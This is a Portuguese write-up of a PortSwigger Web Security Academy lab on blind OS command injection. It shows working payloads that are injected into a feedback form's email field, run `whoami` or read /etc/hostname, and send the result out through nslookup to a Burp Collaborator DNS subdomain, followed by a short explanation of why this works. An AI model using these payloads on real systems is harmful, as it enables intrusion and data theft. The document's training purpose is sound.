# Lab 05 — Blind OS command injection with out-of-band data exfiltration

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration
**Categoria:** OS Command Injection

## Objetivo
Exfiltrar o nome do usuário atual via subdomínio DNS, fazendo o output de `whoami` aparecer como parte do hostname na consulta DNS registrada pelo Burp Collaborator.

## Vulnerabilidade
Evolução do Lab 04: além de provar a injeção, agora exfiltram-se dados reais. O output de qualquer comando pode ser embutido no subdomínio DNS usando substituição de comando do shell (backtick ou `$()`), enviando os dados ao Collaborator via DNS.

## Passos para resolver
1. Copiar subdomínio do Burp Collaborator.
2. Interceptar o formulário de feedback e modificar `email`.
3. Enviar o payload abaixo.
4. No Collaborator, verificar a consulta DNS — o subdomínio terá o resultado de `whoami` como prefixo.

## Payload
```
email=x||nslookup `whoami`.SEU-COLLABORATOR.oastify.com||
```

**Versão URL-encoded:**
```
email=x%7C%7Cnslookup+%60whoami%60.SEU-COLLABORATOR.oastify.com%7C%7C
```

**Variação para exfiltrar mais dados:**
```
email=x||nslookup $(cat /etc/hostname).SEU-COLLABORATOR.oastify.com||
```

## Por que funciona
Os backticks `` `whoami` `` (ou `$(whoami)`) são substituição de comando no bash: o shell executa `whoami`, captura o output e o insere como argumento do `nslookup`. O resultado é que o nslookup resolve `www-data.SEU-COLLABORATOR.oastify.com` (onde `www-data` é o usuário do servidor web). O Collaborator registra o hostname exato da consulta DNS, revelando o dado exfiltrado. Essa técnica funciona para qualquer comando cujo output seja curto o suficiente para caber em um label DNS (máx. 63 caracteres por label).
